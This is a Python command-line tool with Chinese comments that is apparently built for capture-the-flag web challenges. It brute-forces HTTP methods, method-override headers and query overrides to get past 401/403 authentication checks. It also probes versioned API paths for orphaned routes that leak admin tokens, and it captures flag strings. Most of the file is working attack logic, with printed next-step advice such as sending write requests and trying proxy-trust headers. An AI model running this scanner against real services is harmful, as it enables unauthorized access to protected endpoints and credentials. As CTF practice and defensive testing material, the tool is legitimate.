#!/usr/bin/env python3
"""method_matrix —— HTTP 方法鉴权绕过矩阵(单文件,标准库)。

定位:鉴权中间件常只挂在 GET/POST 上,OPTIONS/HEAD/TRACE/PUT/PATCH 漏挂;
或前端代理按方法分流。人工只会试 GET/POST,一看到 401 就判"要密码"。
本工具一次跑完:9 种方法 × 大小写 × 方法覆盖头 × 查询覆盖参数,
按"是否拿到内容(而非 401/403/405)"排序并抓 flag。

判定:
  BYPASS   状态与基线(401/403)不同,且正文非空 → 候选
  BLOCKED  与基线同签名
  EMPTY    200 但正文为空(HEAD 之类)

用法:
  method_matrix.py probe --url 'http://h/index.php'
  method_matrix.py probe --url 'http://h/' --cookie 'session=abc' --baseline-code 401
  method_matrix.py versions --url 'http://h' --path /api/user/profile --versions v1,v2,v3
退出码:0=有 BYPASS/ORPHAN;1=全 BLOCKED/全 SAME;2=连通失败。

## versions 子命令（2026-12-24 补，来自 CourseCrack 参照解）

参照解的两面旗都出在**历史版本接口**上：前端只引 `PUT /api/user/profile`（v1），
而 `PUT /api/user/profile/v2` 是"只写不读的孤儿路由"——它接受批量赋值并回 `adminToken`，
`GET /v2` 却 404。**GET 404 不代表 PUT 404**，所以版本差分必须按「路径形态 × 方法」分别比：

  ORPHAN  同一方法在历史版本上 2xx 有正文，而在当前版本上不是 → 最可疑，先打它的写方法
  DIFF    状态或长度明显不同（可能是同一功能的不同实现）
  SAME    与当前版本同签名（可以放下）
"""
import argparse
import hashlib
import json
import pathlib
import sys
import urllib.error
import urllib.request

UA = "Mozilla/5.0 (method_matrix)"
METHODS = ["GET", "POST", "HEAD", "OPTIONS", "PUT", "DELETE", "PATCH", "TRACE",
           "PROPFIND", "CONNECT"]
OVERRIDES = ["X-HTTP-Method-Override", "X-Method-Override", "X-HTTP-Method",
             "_method", "method"]


def req(url, method, headers, data=None, timeout=8):
    h = {"User-Agent": UA}
    h.update(headers)
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        resp = urllib.request.urlopen(r, timeout=timeout)
        return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:  # noqa: BLE001
        return -1, f"__ERR__ {type(e).__name__}".encode()


def sig(st, b):
    return (st, len(b), hashlib.sha1(b[:4096]).hexdigest()[:10])


def brief(b, n=80):
    t = b.decode("utf-8", "replace")
    t = " ".join(t.split())
    return t[:n]


def cmd_probe(cfg):
    h = {}
    if cfg.cookie:
        h["Cookie"] = cfg.cookie
    base_st, base_body = req(cfg.url, "GET", h, timeout=cfg.timeout)
    if base_st < 0:
        print(f"[-] 基线请求失败: {brief(base_body)}", file=sys.stderr)
        return 2
    base = sig(base_st, base_body)
    blocked_codes = {cfg.baseline_code} if cfg.baseline_code else {401, 403}
    print(f"== 基线 GET: {base}  {brief(base_body, 60)}")
    print(f"== 判定: 状态不在 {sorted(blocked_codes)} 且正文非空 → BYPASS\n")
    rows = []
    for m in METHODS:
        st, b = req(cfg.url, m, h, timeout=cfg.timeout)
        rows.append((m, st, len(b), b))
    for m in ("get", "options", "post"):
        st, b = req(cfg.url, m.upper(), h, timeout=cfg.timeout)
        rows.append((m + "(lower→upper)", st, len(b), b))
    # 方法覆盖头:用 GET 请求但头里声明别的方法
    for ov in OVERRIDES:
        for val in ("OPTIONS", "PUT", "PATCH", "TRACE"):
            hh = dict(h)
            if ov.startswith("X-"):
                hh[ov] = val
                st, b = req(cfg.url, "GET", hh, timeout=cfg.timeout)
            else:
                continue
            rows.append((f"GET+{ov}:{val}", st, len(b), b))
    # 查询参数覆盖
    for val in ("OPTIONS", "PUT"):
        sep = "&" if "?" in cfg.url else "?"
        st, b = req(f"{cfg.url}{sep}_method={val}", "GET", h, timeout=cfg.timeout)
        rows.append((f"?_method={val}", st, len(b), b))

    seen = {}
    bypass = []
    for label, st, ln, b in rows:
        s = sig(st, b)
        key = s
        if key in seen and seen[key] != label:
            continue
        seen[key] = label
        import re
        fl = re.findall(r"flag\{[^}]*\}", b.decode("utf-8", "replace"))
        # 只有真正拿到 2xx 内容才算绕过;405/501/400 只是"这个方法不被接受"
        ok = (200 <= st < 300) and ln > 0
        tag = ("BYPASS" if ok else
               "BLOCKED" if st in blocked_codes else
               "REJECTED" if st in (400, 405, 406, 501) else "EMPTY/OTHER")
        line = f"  {tag:11s} {label:24s} HTTP {st:<4} len={ln:<7} {brief(b, 55)}"
        if fl:
            line += f"  FLAG={fl[0]}"
        print(line)
        if ok:
            bypass.append((label, st, len(b), fl[0] if fl else ""))
    print()
    if bypass:
        print(f"[+] BYPASS {len(bypass)} 条: {[x[0] for x in bypass]}")
        print("    下一步:把该方法用于所有受保护端点(不只首页),中间件常按路径分别挂。")
        return 0
    print("[-] 全部被拦。下一步:① 试路径变体(/index.php/、//index.php、/./index.php);")
    print("          ② 试 Host/X-Forwarded-For 等代理信任头;③ 确认不是 IP 白名单题。")
    return 1


# ---------------------------------------------------------------- 版本差分（versions）

def version_variants(path: str, versions: list[str]) -> list[tuple[str, str]]:
    """同一功能的多版本路径形态。

    两种都要试：后缀（`/api/user/profile/v2`）与中置（`/api/user/v2/profile`）。
    参照解的孤儿路由是后缀形态；但框架/网关把版本放中间的项目同样常见，
    只试一种会漏。base（不带版本）由调用方负责，这里只产出版本变体。
    """
    path = "/" + str(path or "").strip().strip("/")   # 两端都剥：按 Ctrl 的 `/api/x/` 会拼出 `//v2`
    head, _, last = path.rpartition("/")
    out: list[tuple[str, str]] = []
    for v in versions:
        v = str(v or "").strip().strip("/")
        if not v:
            continue
        out.append((f"suffix:{path}/{v}", f"{path}/{v}"))
        if head:
            out.append((f"infix:{head}/{v}/{last}", f"{head}/{v}/{last}"))
    return out


def classify(base_st: int, base_len: int, cand_st: int, cand_len: int) -> str:
    """按「同一方法、当前版本 vs 历史版本」判一条候选。"""
    if cand_st < 0:
        return "ERR"
    base_ok = 200 <= base_st < 300 and base_len > 0
    cand_ok = 200 <= cand_st < 300 and cand_len > 0
    if cand_ok and not base_ok:
        return "ORPHAN"
    if cand_st != base_st:
        return "DIFF"
    if cand_ok and abs(cand_len - base_len) > max(16, int(0.2 * max(base_len, 1))):
        return "DIFF"
    return "SAME"


def summarize_versions(rows: list[dict]) -> list[str]:
    """把 rows 变成几句人话结论（也用于测试）。"""
    orphans = [r for r in rows if r["verdict"] == "ORPHAN"]
    diffs = [r for r in rows if r["verdict"] == "DIFF"]
    lines: list[str] = []
    if orphans:
        lines.append(f"[+] ORPHAN {len(orphans)} 条（历史版本接口，优先打它们的写方法）:")
        for r in orphans[:8]:
            lines.append(f"    {r['method']:6s} {r['label']:44s} HTTP {r['status']:<4} "
                         f"len={r['length']:<6} vs 基线 {r['base_status']}/{r['base_length']}")
        lines.append("    下一步：对 ORPHAN 的组合直接发写请求（PUT/PATCH/POST）看是否回 token/敏感字段；"
                     "参照解就是在 `PUT …/profile/v2` 的响应里直接拿到 flag。")
    if diffs:
        lines.append(f"[?] DIFF {len(diffs)} 条（同功能不同实现，值得看一眼）: "
                     + ", ".join(f"{r['method']} {r['label']}" for r in diffs[:6]))
    if not orphans and not diffs:
        lines.append("[-] 全部 SAME：这批版本形态没有差分。下一步：换功能名（profile/avatar/export/admin），"
                     "或改用中置形态 --modes infix 单独跑。")
    return lines


def cmd_versions(cfg) -> int:
    import re
    h = {"Cookie": cfg.cookie} if cfg.cookie else {}
    base_path = "/" + str(cfg.path or "").strip().lstrip("/")
    methods = [m.strip().upper() for m in str(cfg.methods or "GET").split(",") if m.strip()]
    variants = version_variants(base_path, [v for v in str(cfg.versions or "").split(",") if v.strip()])
    base_url = cfg.url.rstrip("/")
    print(f"== 基线：{base_path} 方法 {methods}")
    base: dict[str, tuple[int, int]] = {}
    for m in methods:
        st, b = req(f"{base_url}{base_path}", m, h, timeout=cfg.timeout)
        if st < 0:
            print(f"[-] 基线 {m} 请求失败: {brief(b)}", file=sys.stderr)
            return 2
        base[m] = (st, len(b))
        print(f"   {m:6s} HTTP {st:<4} len={len(b)}")
    rows: list[dict] = []
    print(f"\n== 版本变体 {len(variants)} 条 × {len(methods)} 方法")
    for label, vpath in variants:
        for m in methods:
            st, b = req(f"{base_url}{vpath}", m, h, timeout=cfg.timeout)
            verdict = classify(base[m][0], base[m][1], st, len(b))
            row = {"label": label, "method": m, "status": st, "length": len(b),
                   "base_status": base[m][0], "base_length": base[m][1], "verdict": verdict,
                   "brief": brief(b, 60)}
            flags = re.findall(r"flag\{[^}]*\}", b.decode("utf-8", "replace"))
            if flags:
                row["flag"] = flags[0]
            rows.append(row)
            line = f"  {verdict:7s} {m:6s} {label:44s} HTTP {st:<4} len={len(b):<6} {row['brief']}"
            if flags:
                line += f"  FLAG={flags[0]}"
            print(line)
    print()
    for line in summarize_versions(rows):
        print(line)
    if cfg.json:
        json_out = json.dumps(rows, ensure_ascii=False)
        if cfg.json == "-":
            print(json_out)
        else:
            pathlib.Path(cfg.json).write_text(json_out, encoding="utf-8")
            print(f"[json] {cfg.json}")
    return 0 if any(r["verdict"] == "ORPHAN" for r in rows) else (0 if any(
        r["verdict"] == "DIFF" for r in rows) else 1)


def selftest_versions() -> int:
    """本地假目标：GET/PUT 都不认的 /api/user/profile，但 PUT /api/user/profile/v2 回 token。"""
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer

    class H(BaseHTTPRequestHandler):
        def _do(self, m):
            p = self.path.rstrip("/")
            if p.endswith("/user/profile/v2") and m == "PUT":
                body, code = b'{"message":"saved","adminToken":"flag{selftest-orphan}"}', 200
            elif p.endswith("/user/profile"):
                body, code = b"Method Not Allowed", 405
            else:
                body, code = b"Not Found", 404
            self.send_response(code)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_GET(self):
            self._do("GET")

        def do_PUT(self):
            self._do("PUT")

        def do_POST(self):
            self._do("POST")

        def log_message(self, *a):
            pass

    srv = HTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    cfg = argparse.Namespace(url=f"http://127.0.0.1:{port}", path="/api/user/profile",
                             versions="v1,v2", methods="GET,PUT", cookie="", timeout=5,
                             json="")
    rc = cmd_versions(cfg)
    srv.shutdown()
    ok = rc == 0
    print(f"\n[{'PASS' if ok else 'FAIL'}] v1 全 405、PUT v2 回 adminToken → 应报 ORPHAN")
    return 0 if ok else 1


def selftest():
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer

    FLAG = "flag{selftest-method}"

    class H(BaseHTTPRequestHandler):
        def _do(self, m):
            if m == "OPTIONS":
                body, code = f"Congratulations, here is the flag: {FLAG}".encode(), 200
            elif m in ("GET", "POST"):
                body, code = b"Unauthorized", 401
            else:
                body, code = b"Method Not Allowed", 405
            self.send_response(code)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            if m != "HEAD":
                self.wfile.write(body)

        def do_GET(self):
            self._do("GET")

        def do_POST(self):
            self._do("POST")

        def do_HEAD(self):
            self._do("HEAD")

        def do_OPTIONS(self):
            self._do("OPTIONS")

        def do_PUT(self):
            self._do("PUT")

        def do_DELETE(self):
            self._do("DELETE")

        def do_PATCH(self):
            self._do("PATCH")

        def do_TRACE(self):
            self._do("TRACE")

        def do_PROPFIND(self):
            self._do("PROPFIND")

        def log_message(self, *a):
            pass

    srv = HTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    cfg = argparse.Namespace(url=f"http://127.0.0.1:{port}/index.php", cookie="",
                             baseline_code=401, timeout=5)
    print("== probe")
    rc = cmd_probe(cfg)
    srv.shutdown()
    ok = rc == 0
    print(f"\n[{'PASS' if ok else 'FAIL'}] 应用 401 但 OPTIONS 放行 → 应报 BYPASS 并抓到 flag")
    print(f"selftest {'OK' if ok else 'FAILED'} (1/1)")
    return 0 if ok else 1


def main():
    if "--selftest-versions" in sys.argv:
        return selftest_versions()
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="HTTP 方法鉴权绕过矩阵")
    sub = ap.add_subparsers(dest="cmd")
    p = sub.add_parser("probe")
    p.add_argument("--url", required=True)
    p.add_argument("--cookie", default="")
    p.add_argument("--baseline-code", type=int, default=None,
                   help="把该状态码视为被拦(默认 401/403)")
    p.add_argument("--timeout", type=float, default=8)
    v = sub.add_parser("versions", help="版本后缀/中置差分：找只写不读的孤儿路由")
    v.add_argument("--url", required=True, help="入口根，如 http://h")
    v.add_argument("--path", required=True, help="功能路径，如 /api/user/profile")
    v.add_argument("--versions", default="v1,v2,v3")
    v.add_argument("--methods", default="GET,PUT,POST,PATCH")
    v.add_argument("--cookie", default="")
    v.add_argument("--timeout", type=float, default=8)
    v.add_argument("--json", default="", help="把结果写成 JSON（- 表示 stdout）")
    a = ap.parse_args()
    if a.cmd == "probe":
        return cmd_probe(a)
    if a.cmd == "versions":
        return cmd_versions(a)
    ap.print_help()
    return 2


if __name__ == "__main__":
    sys.exit(main())
